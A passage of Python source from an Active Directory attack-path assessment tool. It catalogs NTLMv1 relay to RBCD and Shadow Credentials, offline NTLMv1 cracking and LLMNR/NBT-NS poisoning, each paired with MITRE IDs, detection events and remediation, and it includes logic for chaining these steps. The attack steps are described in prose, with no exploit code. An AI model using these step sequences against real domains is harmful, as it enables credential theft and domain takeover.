            "Disable NTLMv1 fallback and monitor Event ID 4624 for "
            "Authentication Package = NTLM V1.",
        ),
    ),
    # RBCD relay: Domain Users → Ntlmv1RelayRBCD → Computer X. Joins the
    # admin-capability family (AdminTo / ReadLAPSPassword). access_capability_only
    # + NOT context-transparent → DumpLSA chains automatically (the S4U
    # Administrator ccache grants a real local-admin session). Template:
    # coerceandrelayntlmtoadcs (coerce/relay) + allowedtoact (RBCD semantics).
    _entry(
        "Ntlmv1RelayRBCD",
        support_kind="supported",
        support_reason=(
            "Coerce the NTLMv1 host, relay its authentication to the DC LDAP, write "
            "msDS-AllowedToActOnBehalfOfOtherIdentity (RBCD) for a controlled delegate, "
            "then S4U2Self+Proxy to mint an Administrator ticket on the victim. "
            "Executed natively via the relay handler."
        ),
        compromise_semantics="access_capability_only",
        compromise_effort="high",
        category="ntlm_relay",
        description=(
            "NTLMv1 coerce-and-relay to RBCD: a domain user coerces the victim "
            "computer, relays its NTLMv1 authentication to the DC, configures "
            "resource-based constrained delegation, and obtains local administrator "
            "access on the victim via S4U."
        ),
        vuln_key="ntlmv1_relay_rbcd",
        source_tier_gated=False,
        remediation_complexity="high",
        remediation_effort=(
            "Disable NTLMv1 (LmCompatibilityLevel ≥ 3) via GPO; enforce LDAP signing "
            "and channel binding (drop-the-MIC is blocked when signing is enforced); "
            "remove authentication-coercion vectors (disable vulnerable RPC services). "
            "Any one of these closes this avenue."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1557.001",
        mitre_technique_name="Adversary-in-the-Middle: LLMNR/NBT-NS Poisoning and SMB Relay",
        detection_event_ids=("4768", "4769", "5136", "4741"),
        bh_native=False,
        bh_cypher_names=("Ntlmv1RelayRBCD",),
        source_context_requirement="user_credentials",
        execution_target_access_requirement="computer_reachable",
    ),
    # Shadow Credentials relay: Domain Users → Ntlmv1RelayShadowCreds → Computer X.
    # Credential-granting (like ReadGMSAPassword): PKINIT yields the machine NT
    # hash directly → SHORTER path, no DumpLSA. credential_access_only →
    # provides credential_recovered, which does NOT satisfy DumpLSA's
    # local_admin_session requirement. Template: coerceandrelayntlmtoadcs +
    # HasShadowCredentials (Shadow Creds semantics).
    _entry(
        "Ntlmv1RelayShadowCreds",
        support_kind="supported",
        support_reason=(
            "Coerce the NTLMv1 host, relay its authentication to the DC LDAP, append "
            "msDS-KeyCredentialLink (Shadow Credentials), then PKINIT with the minted "
            "key to recover the victim machine NT hash directly. Requires ADCS PKI. "
            "Executed natively via the relay handler."
        ),
        compromise_semantics="credential_access_only",
        compromise_effort="high",
        category="ntlm_relay",
        description=(
            "NTLMv1 coerce-and-relay to Shadow Credentials: a domain user coerces the "
            "victim computer, relays its NTLMv1 authentication to the DC, writes a "
            "key credential, and recovers the victim's machine NT hash via PKINIT."
        ),
        vuln_key="ntlmv1_relay_shadowcreds",
        source_tier_gated=False,
        remediation_complexity="high",
        remediation_effort=(
            "Disable NTLMv1 (LmCompatibilityLevel ≥ 3); enforce LDAP signing and "
            "channel binding; harden ADCS/PKINIT (this avenue writes a key credential "
            "and needs the PKI). Any one of these closes this avenue."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1557.001",
        mitre_technique_name="Adversary-in-the-Middle: LLMNR/NBT-NS Poisoning and SMB Relay",
        detection_event_ids=("4768", "4769", "5136"),
        bh_native=False,
        bh_cypher_names=("Ntlmv1RelayShadowCreds",),
        source_context_requirement="user_credentials",
        execution_target_access_requirement="computer_reachable",
    ),
    # Offline NTLMv1 crack: Domain Users → CrackNTLMv1 → Computer X. The MOST
    # universal NTLMv1 technique — no relay target, no reflection/signing/CBT
    # dependency, works single-DC and against any machine account. ADscan can
    # coerce + capture the NTLMv1 challenge/response, but it does NOT perform the
    # offline crack: there is no crack.sh submission, DES rainbow-table, or GPU
    # (hashcat 14000) integration, so we cannot recover the machine NT hash on
    # our own. The step is therefore ``unsupported`` (capture-only) — it is
    # surfaced as a manual follow-up, not an automated capability. It models a
    # credential_access_only avenue so the graph reasons about it correctly, but
    # the operator must run the crack out-of-band.
    #
    # ``finding_basis="execution_outcome"``: unlike an ACL or a certificate
    # template, this edge records no misconfiguration ADscan read out of the
    # directory — the directory weakness behind it (NTLMv1 still negotiable) is
    # already reported on its own key, ``ntlmv1_enabled``. What this edge adds is
    # only the offline crack, and whether that crack lands is unknown until
    # someone runs it. So when its edges are all not-assessed there is nothing
    # observed left to report, and a separate open finding would bill the client
    # for the absence of a crack backend rather than for anything in their AD.
    _entry(
        "CrackNTLMv1",
        support_kind="unsupported",
        execution_determinism="probabilistic",
        finding_basis="execution_outcome",
        support_reason=(
            "The coerced host's NetNTLMv1 challenge/response is captured, then "
            "cracked offline to recover the machine account NT hash."
        ),
        compromise_semantics="credential_access_only",
        compromise_effort="high",
        category="ntlm_relay",
        description=(
            "NTLMv1 offline crack: a domain user coerces the victim computer, captures "
            "its NTLMv1 response, and cracks it offline to recover the victim's machine "
            "account NT hash. The most universal NTLMv1 avenue, independent of relay "
            "viability, LDAP signing, channel binding, ADCS, or DC count."
        ),
        vuln_key="ntlmv1_crack",
        source_tier_gated=False,
        remediation_complexity="high",
        remediation_effort=(
            "Disable NTLMv1 (LmCompatibilityLevel ≥ 3) via GPO and remove "
            "authentication-coercion vectors. Unlike the relay avenues, LDAP signing "
            "and channel binding do NOT mitigate this. Only disabling NTLMv1 itself "
            "closes it (the crack is offline)."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1187",
        mitre_technique_name="Forced Authentication",
        detection_event_ids=("4768", "4769"),
        bh_native=False,
        bh_cypher_names=("CrackNTLMv1",),
        source_context_requirement="user_credentials",
        execution_target_access_requirement="computer_reachable",
    ),
    # ── Broadcast name-resolution poisoning → NetNTLMv2 capture → offline crack ──
    # Source is the UNAUTHENTICATED_PRINCIPAL: no credential is held. An attacker
    # sitting on the victim's L2 broadcast segment answers LLMNR / NBT-NS / mDNS
    # name lookups, captures the responding user's NetNTLMv2 challenge/response,
    # and recovers the account password by offline cracking. Distinct from the
    # NTLMv1 steps above by design:
    #   * NTLMv1 (CrackNTLMv1 / Ntlmv1Relay*) is higher likelihood/impact — the
    #     DES-based v1 response cracks near-instantly to the raw NT hash and is
    #     pass-the-hash / silver-ticket capable without recovering the plaintext.
    #     Those steps keep their own entries + vuln_keys; do NOT fold v1 here.
    #   * This step is NETNTLMv2-specific: it must be cracked back to the
    #     cleartext password before it is usable (no PtH from a v2 response), so
    #     it materializes ONLY on crack success (a proven, usable credential),
    #     never on bare capture — the capture on its own is the LLMNR/NBT-NS
    #     poisoning FINDING, materialized separately.
    # source_context_requirement="none" — like asreproasting/timeroasting, the
    # technique needs no prior credential. compromise_semantics =
    # direct_target_compromise: a cracked user NetNTLMv2 IS that user (same as a
    # cracked AS-REP), so the edge terminates on the compromised principal.
    _entry(
        "PoisonCaptureNtlmv2Crack",
        support_kind="supported",
        execution_determinism="probabilistic",
        # A capture needs a victim to ask for a name on the segment: the
        # background capture job and the password-recovery outcome seam record
        # the step (``poisoning_crack_routes``); a route cannot trigger it.
        producer_proven="the broadcast capture and its password recovery",
        support_reason=(
            "A rogue name-resolution service on the victim's local broadcast segment "
            "answered a lookup, captured the victim user's NetNTLMv2 authentication, "
            "and recovered the account password through offline cracking, yielding a "
            "usable domain credential from an unauthenticated position."
        ),
        compromise_semantics="direct_target_compromise",
        compromise_effort="high",
        source_context_requirement="none",
        category="credential_access",
        description=(
            "Broadcast name-resolution poisoning to NetNTLMv2 capture and offline "
            "crack: an unauthenticated attacker on the same local network segment as "
            "the victim answers LLMNR, NBT-NS, and mDNS name-resolution requests with "
            "a rogue address, causing the victim to authenticate to the attacker. The "
            "captured NetNTLMv2 challenge/response is then cracked offline to recover "
            "the user's cleartext password, converting a wire capture into a usable "
            "domain credential without any prior access."
        ),
        vuln_key="llmnr_nbtns_poisoning",
        source_tier_gated=False,
        remediation_complexity="low",
        remediation_effort=(
            "Disable multicast and broadcast name resolution so there is nothing to "
            "poison: turn off LLMNR (GPO: Computer Configuration → Administrative "
            "Templates → Network → DNS Client → 'Turn off multicast name resolution' "
            "= Enabled) and disable NetBIOS over TCP/IP (NBT-NS) on all interfaces "
            "via DHCP option 001 or per-adapter configuration. Enforce a strong "
            "password policy so any captured response cannot be cracked offline."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1557.001",
        mitre_technique_name=(
            "Adversary-in-the-Middle: LLMNR/NBT-NS Poisoning and SMB Relay"
        ),
        detection_event_ids=("4624", "4648"),
        bh_native=False,
        bh_cypher_names=("PoisonCaptureNtlmv2Crack",),
        execution_target_access_requirement="none",
    ),
)


# ── Credential-context helpers ────────────────────────────────────────────────

_SEMANTICS_TO_PROVIDES: dict[str, str] = {
    "direct_target_compromise": "credential_recovered",
    "access_capability_only": "local_admin_session",
    "context_only": "none",
    "credential_access_only": "credential_recovered",
    "other": "none",
}

_CONTEXT_COMPAT: dict[str, frozenset[str]] = {
    # user_credentials intentionally does NOT satisfy local_admin_session:
    # AdminTo / CanPSRemote produce a session, not credentials, so they
    # cannot chain directly into dump-type edges (DumpLSASS, DumpLSA, DumpDPAPI etc.).
    "user_credentials": frozenset({"user_credentials", "none"}),
    "credential_recovered": frozenset(
        {"user_credentials", "none", "machine_credential"}
    ),
    "local_admin_session": frozenset({"local_admin_session", "none"}),
    # An established XpCmdshell RCE channel on the SQL host. Only the MSSQL
    # SYSTEM-escalation follow-ups require it; nothing "credential-recovered" is
    # produced by the RCE alone, so it satisfies only its own requirement (plus
    # the always-satisfiable "none"). Mirrors the local_admin_session pattern:
    # a session, not credentials.
    "mssql_rce_session": frozenset({"mssql_rce_session", "none"}),
    "none": frozenset({"none"}),
}


def provides_context_from_semantics(compromise_semantics: str) -> str:
    """Return the credential context produced by an edge with the given semantics.

    Derived from the existing ``compromise_semantics`` field — no new catalog
    annotation required for most edges.
    """
    return _SEMANTICS_TO_PROVIDES.get(str(compromise_semantics or ""), "none")


def edges_chain_compatible(
    prev_compromise_semantics: str | None,
    next_source_context_requirement: str,
) -> bool:
    """Return True when an edge may immediately follow another in a DFS path.

    Args:
        prev_compromise_semantics: The ``compromise_semantics`` of the previous
            edge, or ``None`` when the next edge is the first in a path
            (implicit ``user_credentials`` at path start).
        next_source_context_requirement: The ``source_context_requirement`` of
            the candidate next edge.
    """
    if prev_compromise_semantics is None:
        provides = "user_credentials"
    else:
        provides = _SEMANTICS_TO_PROVIDES.get(
            str(prev_compromise_semantics or ""), "none"
        )
    allowed = _CONTEXT_COMPAT.get(provides, frozenset())
    return next_source_context_requirement in allowed


def provides_context_for_entry(entry: AttackStepCatalogEntry) -> str:
    """Return the credential/session context an edge PRODUCES for the next edge.

    Prefers the explicit per-edge ``provides_context`` override (set only where the
    semantics-derived context is too coarse — e.g. ``XpCmdshell`` →
    ``mssql_rce_session``); otherwise falls back to the context derived from
    ``compromise_semantics``.  Keeping the fallback means every existing edge is
    unchanged; only edges that set the override differ.
    """
    if entry.provides_context:
        return entry.provides_context
    return provides_context_from_semantics(entry.compromise_semantics)


def context_requirement_satisfied(
    prev_provides: str | None,
    next_source_context_requirement: str,
) -> bool:
    """Return True when an edge PROVIDING ``prev_provides`` may be immediately
    followed by an edge REQUIRING ``next_source_context_requirement``.

    Unlike :func:`edges_chain_compatible` (which maps ``compromise_semantics`` →
    provides internally, so it cannot honour a per-edge ``provides_context``
    override), this takes the already-resolved produced context directly — the DFS
    resolves it via :func:`provides_context_for_entry` so the ``XpCmdshell`` →
    ``mssql_rce_session`` override is respected.

    ``prev_provides is None`` means the start of a path (or an all-transparent
    prefix), which implicitly provides ``user_credentials``.
    """
    provides = "user_credentials" if prev_provides is None else prev_provides
    allowed = _CONTEXT_COMPAT.get(provides, frozenset())
    return next_source_context_requirement in allowed


# ── Carry-forward host-session grants ─────────────────────────────────────────
#
# The PRECISE session context a completed ACCESS edge grants on the host it lands
# on — used by the attack-path execution gate to carry a proven foothold into the
# next post-exploitation (``EdgeKind.DERIVED``) step of the SAME chain.
#
# This is DELIBERATELY finer than ``_SEMANTICS_TO_PROVIDES`` (which coarsely maps
# every ``access_capability_only`` edge → ``local_admin_session`` so the DFS lets
# post-ex follow). For the carry-forward GATE the distinction matters: a SQL
# session is NOT a local-admin session, and a CanPSRemote/CanRDP shell runs as the
# acting user, not as admin. Keeping this table separate from the DFS provides map
# is what lets ``SQLAccess → DumpLSA`` be BLOCKED at the gate (a SQL session does
# not satisfy DumpLSA's ``local_admin_session`` requirement) without moving path
# discovery. The keys ARE the set of access edges whose success establishes a
# reusable host session; a relation absent here grants no carry-forward foothold.
_HOST_ACCESS_SESSION_GRANTS: dict[str, str] = {
    # Full local admin → LSASS / SAM / SYSTEM. Satisfies local_admin_session.
    "adminto": "local_admin_session",
    "hassession": "local_admin_session",
    # A SQL session that reaches OS command execution (once xp_cmdshell) — the
    # mssql_rce_session context the MSSQL SYSTEM-escalation follow-ups require. It
    # is NOT a local-admin session, so it does NOT satisfy the dump-type edges.
    "sqladmin": "mssql_rce_session",
    "sqlaccess": "mssql_rce_session",
    # A shell as the acting principal (WinRM / RDP / DCOM session). Satisfies a
    # user-context post-ex run (e.g. that user's own DPAPI blobs), NOT admin.
    "canpsremote": "user_credentials",
    "canrdp": "user_credentials",
    "executedcom": "user_credentials",
}


def access_session_grant_for_relation(relation: str) -> str | None:
    """Return the host-session context a completed ACCESS edge grants, or ``None``.

    ``None`` means the relation is not a session-granting access edge, so its
    success establishes no carry-forward foothold on the target host. Keyed
    punctuation-insensitively (a PascalCase ``AdminTo`` resolves to ``adminto``).
    """
    return _HOST_ACCESS_SESSION_GRANTS.get(_relation_lookup_key(relation))


def access_grant_satisfies_requirement(grant: str, requirement: str) -> bool:
    """Return whether a host session PROVIDING ``grant`` satisfies a consumer
    REQUIRING ``requirement``.

    Reuses the one context-compatibility SSOT (:data:`_CONTEXT_COMPAT`) that the
    DFS chain gate uses, so "does this access level cover this post-ex step" is
    answered exactly once. ``local_admin_session`` covers ``local_admin_session``
    (and ``none``); ``mssql_rce_session`` covers only its own; ``user_credentials``
    covers ``user_credentials`` / ``none`` — so ``AdminTo → DumpLSA`` allows and
    ``SQLAccess → DumpLSA`` blocks. A user-level session (CanPSRemote / CanRDP /
    ExecuteDCOM) satisfies a ``user_credentials`` post-ex step but NOT a dump-type
    edge (which requires ``local_admin_session``), because ADscan's dump routines
    read machine secrets off the host and genuinely need an admin session.
    """
    allowed = _CONTEXT_COMPAT.get(str(grant or ""), frozenset())
    return str(requirement or "") in allowed


def get_attack_step_catalog() -> tuple[AttackStepCatalogEntry, ...]:
    """Return all raw catalog entries as a tuple (pre-narrative-enrichment).

    Use this for validation and testing of catalog-level fields.
    For runtime lookups, use :data:`ATTACK_STEP_CATALOG` or
    :func:`get_attack_step_entry`.
    """
    return _CATALOG_ENTRIES


ATTACK_STEP_CATALOG: dict[str, AttackStepCatalogEntry] = {
    entry.relation: entry for entry in _CATALOG_ENTRIES if entry.relation
}

_RELATIONS_REQUIRING_EXECUTION_CONTEXT: frozenset[str] = frozenset(
    {
        "adminto",
        "sqlaccess",
        "sqladmin",
        "canrdp",
        "canpsremote",
        "hassession",
        "allowedtodelegate",
        "allowedtoact",
        "adcsesc1",
        "adcsesc3",
        "adcsesc4",
        "adcsesc8",
        "adcsesc11",
        "coerceandrelayntlmtoadcs",
        "dumplsa",
        "dumpdpapi",
        "genericall",
        "genericwrite",
        "forcechangepassword",
        "addself",
        "addmember",
        "readgmsapassword",
        "readlapspassword",
        "writedacl",
        "writeowner",
        "writespn",
        "spnjack",
        "writeaccountrestrictions",
        "owns",
        "dcsync",
        "kerberoasting",
        "writelogonscript",
    }
)
# Class rule, not a hand list: every SUPPORTED ADCS technique enrolls / administers
# as a principal ADscan must control, so it needs the same execution context as
# ESC1/3/4/8/11. The hand list above silently omitted ESC2/5/6/7/9/13/14/15, which
# made the readiness gate skip them and judge a path by a LATER step whose source
# is only reachable after the ADCS step succeeds. Deriving from the catalog keeps
# a newly supported ESC from re-opening the gap.
_RELATIONS_REQUIRING_EXECUTION_CONTEXT = _RELATIONS_REQUIRING_EXECUTION_CONTEXT | frozenset(
    key
    for key, _entry in ATTACK_STEP_CATALOG.items()
    if _entry.category == "adcs" and _entry.support_kind == "supported"
) | frozenset({"addkeycredentiallink", "allextendedrights"})
# ``requires_execution_context`` answers ONE question: does this step need a
# controlled SOURCE principal that the step-actor SSOT must confirm before the
# route may start. It does NOT decide which step a route starts from: that is
# the first supported step, whatever its relation (the readiness selector in
# ``attack_path_execution``). A second flag used to pick that step from this
# list; every supported technique outside it was skipped and the route was then
# judged by a later step whose source is only controlled after the earlier ones.
for _relation, _entry_value in list(ATTACK_STEP_CATALOG.items()):
    ATTACK_STEP_CATALOG[_relation] = replace(
        _entry_value,
        requires_execution_context=(
            _relation in _RELATIONS_REQUIRING_EXECUTION_CONTEXT
        ),
    )

_RELATION_ALIASES_BY_KEY: dict[str, str] = {
    # BloodHound CE ADCS relation variants.
    "adcsesc6a": "adcsesc6",
    "adcsesc6b": "adcsesc6",
    "adcsesc9a": "adcsesc9",
    "adcsesc9b": "adcsesc9",
    "adcsesc10a": "adcsesc10",
    "adcsesc10b": "adcsesc10",
    # Delegation relation names in CE.
    "allowedtoactonbehalfofotheridentity": "allowedtoact",
    # Writing msDS-AllowedToActOnBehalfOfOtherIdentity is the User-Account-
    # Restrictions property-set write the native collector emits as
    # WriteAccountRestrictions (the former standalone AddAllowedToAct edge was
    # consolidated into it).
    "addallowedtoactonbehalfofotheridentity": "writeaccountrestrictions",
    # KeyCredentialLink typo variants (BloodHound uses various spellings).
    "addkeycreatentiallink": "addkeycredentiallink",
    "addkeycredentiallinks": "addkeycredentiallink",
    # Account restriction property-set variants.
    "writeaccountrestriction": "writeaccountrestrictions",
    "writeaccountrestrictions": "writeaccountrestrictions",
    # MS17-010 alias.
    "ms17010": "ms17-010",
}


def _relation_lookup_key(relation: str) -> str:
    """Return a punctuation-insensitive key for relation lookup."""
    return re.sub(r"[^a-z0-9]+", "", str(relation or "").strip().lower())


def relation_dispatch_key(relation: str) -> str:
    """The ONE spelling a relation is compared under where it is dispatched.

    A relation has two names: the one the graph writes (``XpCmdshell``,
    ``MssqlSeImpersonateEscalation``) and this catalog's key (``xp_cmdshell``,
    ``mssql_seimpersonate_escalation``). Both, and any other casing or
    punctuation, reduce to the same lower-case alphanumeric key
    (``xpcmdshell``). The step dispatcher and the support maps compare under it,
    so a second spelling never needs a second arm.
    """
    return _relation_lookup_key(relation)


@lru_cache(maxsize=None)
def normalize_relation(relation: str) -> str:
    """Normalize relation names for robust catalog lookups.

    Reads only the module-level ``_RELATION_ALIASES_BY_KEY`` (built once at
    import, never mutated) and ``_relation_lookup_key`` (a pure regex sub), so
    the output depends only on the single hashable ``str`` argument — safe to
    memoize across domains. The distinct relation set in a domain is small and
    bounded, so an unbounded cache is memory-safe.
    """
    raw = str(relation or "").strip().lower()
    if not raw:
        return ""
    alias = _RELATION_ALIASES_BY_KEY.get(_relation_lookup_key(raw))
    if alias:
        return alias
    return raw


def get_attack_step_entry(relation: str) -> AttackStepCatalogEntry | None:
    """Return one catalog entry by relation name.

    Falls back to a punctuation-insensitive match so a PascalCase BloodHound
    relation (e.g. ``MssqlLinkedServerLateral``) resolves to a snake_case catalog
    key (``mssql_linked_server_lateral``). ``normalize_relation`` only l-cases, so
    without this fallback the multi-word MSSQL entries could never be looked up by
    their emitted relation name. The secondary index has no key collisions
    (asserted by tests).
    """
    normalized = normalize_relation(relation)
    entry = ATTACK_STEP_CATALOG.get(normalized)
    if entry is not None:
        return entry
    return _CATALOG_BY_LOOKUP_KEY.get(_relation_lookup_key(normalized))


def step_state_semantics(relation: str) -> Any:
    """The object-state semantics of ``relation``, read from this catalog.

    The provider ``adscan_core.reporting.object_state_track`` reads through
    (installed at the bottom of this module): the step's ``resulting_state`` and
    its client-facing phrase. A relation the catalog does not know carries no
    state.
    """
    from adscan_core.reporting.object_state_track import (  # noqa: PLC0415
        StepStateSemantics,
    )
    from adscan_internal.services.attack_relation_labels import (  # noqa: PLC0415
        business_relation_phrase,
    )

    entry = get_attack_step_entry(relation)
    label = business_relation_phrase(str(relation or ""))
    if entry is None:
        return StepStateSemantics(resulting_state=None, label=label)
    return StepStateSemantics(resulting_state=entry.resulting_state, label=label)


#: Per-step display statuses that a ``structural`` reclassification must NEVER
#: overwrite — a proven step, a safety abstention, an observed configuration
#: close, or an availability/support verdict always outranks ``structural``.
#: (Doctrine: ``structural`` applies ONLY when the step would otherwise be a
#: non-executed / theoretical context hop.)
_STRUCTURAL_PRESERVED_STATUSES: frozenset[str] = frozenset(
    {
        "success",
        "succeeded",
        "exploited",
        "domain_compromised",
        "partial",
        "blocked",
        "safety_blocked",
        "closed_by_configuration",
        "unavailable",
        "unsupported",
    }
)


def derive_step_display_status(relation: str, raw_status: object) -> object:
    """Return the per-step display status, upgrading a non-executed structural hop.

    A step whose edge is ``compromise_semantics="context_only"`` (MemberOf and the
    other structural / credential-reuse context pivots) is a FACT that requires no
    execution — it must render as ``structural``, never ``theoretical`` (which
    reads as a contradiction inside an exploited chain). This is the single source
    of truth for that reclassification; consumers (the display record / snapshot,
    the PDF, the web) read the baked ``structural`` status rather than
    re-deriving it per surface.

    Doctrine-guarded: the override applies ONLY when the step would otherwise be
    non-executed / theoretical. A proven step (``success`` / ``domain_compromised``),
    a safety abstention (``blocked`` / ``safety_blocked``), an observed config close
    (``closed_by_configuration``), or an availability/support verdict always
    outranks ``structural`` and is returned unchanged. A non-``context_only``
    relation is returned unchanged.

    Args:
        relation: The edge relation (BloodHound-style name, any casing).
        raw_status: The step's underlying status (may be ``None`` / empty).

    Returns:
        ``"structural"`` for a non-executed ``context_only`` step; otherwise
        ``raw_status`` unchanged.
    """
    status_key = str(raw_status or "").strip().lower()
    if status_key in _STRUCTURAL_PRESERVED_STATUSES:
        return raw_status
    entry = get_attack_step_entry(relation)
    if entry is not None and entry.compromise_semantics == "context_only":
        return "structural"
    return raw_status


# ── Credential-context lookups keyed by the punctuation-insensitive relation ──
# form the DFS emits (BloodHound PascalCase ``MssqlTokenTheftEscalation`` →
# ``mssqltokentheftescalation``).  Keyed the SAME way as ``get_attack_step_entry``'s
# secondary index so the underscored MSSQL entries resolve from their emitted
# relation label — otherwise the credential-context gate silently misses them and
# every MSSQL escalation defaults to ``user_credentials`` (the DarkZero ordering
# bug: the SYSTEM-escalation chained directly off the linked-server hop instead of
# after XpCmdshell).
_RELATION_PROVIDES_BY_LOOKUP: dict[str, str] = {
    _relation_lookup_key(e.relation): provides_context_for_entry(e)
    for e in _CATALOG_ENTRIES
    if e.relation
}
_RELATION_REQUIRES_BY_LOOKUP: dict[str, str] = {
    _relation_lookup_key(e.relation): e.source_context_requirement
    for e in _CATALOG_ENTRIES
    if e.relation
}


def provides_context_for_relation(relation: str) -> str | None:
    """Return the context an edge PRODUCES, resolved from its emitted relation label.

    Punctuation-insensitive so a PascalCase ``XpCmdshell`` resolves to the
    snake_case ``xp_cmdshell`` catalog key.  Returns ``None`` for an unknown
    relation so the caller can pick its own default.
    """
    return _RELATION_PROVIDES_BY_LOOKUP.get(_relation_lookup_key(relation))


def required_context_for_relation(relation: str) -> str:
    """Return the context an edge REQUIRES of its source, from its emitted label.

    Punctuation-insensitive (see :func:`provides_context_for_relation`).  Unknown
    relations default to ``user_credentials`` — the safest default (most edges).
    """
    return _RELATION_REQUIRES_BY_LOOKUP.get(
        _relation_lookup_key(relation), "user_credentials"
    )


def step_finding_key(relation: str) -> str:
    """The finding a step of ``relation`` is an instance of (``""`` when none).

    The catalog entry's ``vuln_key`` first. A few credential steps carry no
    ``vuln_key`` on purpose (``passwordinshare``, ``userdescription``,
    ``gpppassword``, ``ldapanonymousbind``: their finding is emitted by the scan's
    own detector, never derived from the edge, so the edge classifier must not
    treat them as exploitation edges). For those the finding is the declared join
    ``VULN_CATALOG_STEP_RELATIONS`` (finding -> relation), read in reverse.

    Read-side only: this answers "which finding is this step" for a surface that
    groups steps under findings (the remediation screens). It never feeds edge
    classification or finding production.
    """
    entry = get_attack_step_entry(relation)
    key = str(entry.vuln_key or "").strip() if entry is not None else ""
    if key:
        return key
    return _declared_step_findings().get(normalize_relation(relation), "")


@lru_cache(maxsize=1)
def _declared_step_findings() -> dict[str, str]:
    """relation -> finding for the steps whose catalog entry names no finding."""
    from adscan_core.reporting.vuln_catalog_meta import (  # noqa: PLC0415
        VULN_CATALOG_STEP_RELATIONS,
    )

    out: dict[str, str] = {}
    for finding, relation in VULN_CATALOG_STEP_RELATIONS.items():
        rel = normalize_relation(relation)
        entry = ATTACK_STEP_CATALOG.get(rel)
        if entry is not None and str(entry.vuln_key or "").strip():
            continue
        out.setdefault(rel, finding)
    return out


@lru_cache(maxsize=1)
def _finding_relations() -> dict[str, tuple[str, ...]]:
    """finding -> the relations :func:`step_finding_key` joins to it."""
    out: dict[str, list[str]] = {}
    for relation in ATTACK_STEP_CATALOG:
        finding = step_finding_key(relation)
        if finding:
            out.setdefault(finding, []).append(relation)
    return {finding: tuple(relations) for finding, relations in out.items()}


def relations_for_finding(vuln_key: str) -> tuple[str, ...]:
    """The step relations that are instances of a finding (empty: not an attack step)."""
    return _finding_relations().get(str(vuln_key or "").strip(), ())


def finding_refs_for_technique(
    relation: str, domains: Iterable[str]
) -> list[dict[str, str]]:
    """The findings a remediation row for ``relation`` points at, one per domain.

    A technique is reported as the finding its catalog entry names
    (``vuln_key``), once per domain it was found in. The remediation ranking
    stamps these references so every surface (the report's Start Here table,
    the web's Remediation page) sends the reader to the finding, which is the
    one place that carries the remediation steps, the commands and the
    verification, instead of repeating them per technique. A technique with no
    finding of its own (structural scaffolding) yields no reference.
    """
    key = step_finding_key(relation)
    if not key:
        return []
    names = sorted({str(d).strip() for d in domains if str(d or "").strip()}, key=str.lower)
    return [{"domain": name, "key": key} for name in names]


def normalize_execution_relation(relation: str) -> str:
    """Return the canonical execution-family relation for one relation."""
    entry = get_attack_step_entry(relation)
    if entry and entry.execution_relation_alias:
        return entry.execution_relation_alias
    return normalize_relation(relation)


def list_attack_step_entries() -> list[AttackStepCatalogEntry]:
    """Return all catalog entries sorted by relation."""
    return [ATTACK_STEP_CATALOG[key] for key in sorted(ATTACK_STEP_CATALOG.keys())]


def get_producer_proven_relations() -> dict[str, str]:
    """``{relation: the discovery phase that proves it}`` for producer-proven steps.

    Keyed by the catalog key and by its punctuation-stripped lookup form, like
    :func:`get_relation_notes_by_support_kind`.
    """
    out: dict[str, str] = {}
    for relation, entry in ATTACK_STEP_CATALOG.items():
        if not entry.producer_proven:
            continue
        out[relation] = entry.producer_proven
        out.setdefault(relation.replace("_", ""), entry.producer_proven)
    return out


def get_relation_notes_by_support_kind(support_kind: SupportKind) -> dict[str, str]:
    """Return relation->reason map for one support kind.

    Keyed by BOTH the snake_case catalog key AND its punctuation-stripped lookup
    form (e.g. ``mssql_linked_server_lateral`` AND ``mssqllinkedserverlateral``).
    The execution engine looks these maps up by the raw BloodHound relation label
    lowercased (``step_action.lower()`` → ``mssqllinkedserverlateral``), which only
    matched catalog keys that happen to be punctuation-free (``memberof``,
    ``localadminpassreuse``). Underscored keys (``xp_cmdshell``,
    ``mssql_linked_server_lateral``, ``mssql_seimpersonate_escalation`` …) silently
    missed — so a context relation was NOT passed through and a supported relation
    hit the "unknown supported step" fallthrough. The stripped alias closes that
    gap for every relation; the punctuation-free keys are unchanged (alias == key).
    """
    out: dict[str, str] = {}
    for relation, entry in ATTACK_STEP_CATALOG.items():
        if entry.support_kind != support_kind:
            continue
        out[relation] = entry.support_reason
        out.setdefault(_relation_lookup_key(relation), entry.support_reason)
    return out


def relation_requires_execution_context(relation: str) -> bool:
    """Return whether a relation needs an execution credential context."""
    entry = get_attack_step_entry(normalize_execution_relation(relation))
    if entry is None:
        return False
    return bool(entry.requires_execution_context)


def relation_requires_reachable_computer_target(relation: str) -> bool:
    """Return whether a relation needs the target computer to be reachable now."""
    entry = get_attack_step_entry(normalize_execution_relation(relation))
    if entry is None:
        return False
    return entry.execution_target_access_requirement == "computer_reachable"


def is_probabilistic_step(relation: str) -> bool:
    """Return True when a step's success is crack/guess-gated (probabilistic).

    Probabilistic steps — Kerberoasting, AS-REP Roasting, password spraying, and
    any offline-crack / online-guess relation — succeed only if a recovered secret
    cracks or a guess lands, so trying MORE candidates raises the odds. Deterministic
    steps (writes, ACL edits, delegation primitives) succeed outright, so one is
    enough. Unknown relations default to deterministic (the conservative
    single-destructive-action choice).
    """
    entry = get_attack_step_entry(normalize_execution_relation(relation))
    if entry is None:
        return False
    return entry.execution_determinism == "probabilistic"


def finding_basis_for_relation(relation: str) -> FindingBasis:
    """Return what makes *relation* a client finding when it was not executed.

    See :data:`FindingBasis`. An unknown relation resolves to
    ``"observed_configuration"`` — the safe direction, because the alternative is
    silently dropping a real finding from the client's inventory.

    Args:
        relation: A graph edge's ``relation`` token, in any casing.

    Returns:
        ``"observed_configuration"`` or ``"execution_outcome"``.
    """
    entry = get_attack_step_entry(normalize_execution_relation(relation))
    if entry is None:
        return "observed_configuration"
    return entry.finding_basis


def source_tier_gated_for_relation(relation: str) -> bool:
    """Return whether *relation*'s finding is TIER-GATED (vs always-fire CONDITION).

    ``True`` means the finding fires only when the SOURCE PRINCIPAL crosses a
    boundary it should not (the tier-jump SSOT gate in
    :mod:`adscan_internal.services.attack_graph_findings`): DCSync, the generic
    control group, constrained delegation, RBCD write, LAPS/gMSA read, the ADCS
    ESCs. ``False`` is a CONDITION finding that always fires on its condition
    (kerberoast / asreproast, SMBv1, the CVEs, unconstrained delegation, the
    privileged-session finding, …) — it BYPASSES the tier-jump gate.

    An unknown relation resolves to ``False`` — the safe direction: a CONDITION
